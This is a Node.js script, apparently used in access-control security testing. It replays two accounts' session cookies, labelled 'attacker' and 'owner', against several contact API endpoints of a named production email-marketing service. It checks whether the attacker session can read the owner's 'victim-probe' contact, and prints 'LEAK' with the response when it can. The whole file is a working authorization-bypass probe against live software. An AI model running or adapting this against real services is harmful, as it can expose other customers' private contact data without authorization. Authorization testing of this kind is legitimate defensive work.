const fs = require('fs');

const CT = '6b3583155be0453d44e2cb2b';
const C1 = fs.readFileSync('cookie1.txt', 'utf8');
const C2 = fs.readFileSync('cookie2.txt', 'utf8');

const paths = [
  `/REST/contacts/v2/contacts/${CT}`,
  `/REST/contacts/v2/contacts?contactId=${CT}`,
  `/REST/contacts/v2/contact/${CT}`,
  `/REST/contacts/v2/contacts?ids=${CT}`,
  `/REST/contacts/v2/contacts?search=victim-probe`,
  `/REST/contacts/v1/contacts?contactId=${CT}`,
];

(async () => {
  for (const path of paths) {
    for (const [who, ck] of [['acc1(attacker)', C1], ['acc2(owner) ', C2]]) {
      const r = await fetch('https://app.omnisend.com' + path, { headers: { cookie: ck, accept: 'application/json' } });
      const t = (await r.text()).replace(/\s+/g, ' ');
      const hit = t.includes('victim-probe');
      console.log(`${who} ${r.status} ${hit ? 'LEAK' : '    '} ${path.slice(0, 60)}`);
      if (hit && who.startsWith('acc1')) console.log(`      ${t.slice(0, 220)}`);
    }
    console.log('');
  }
})();
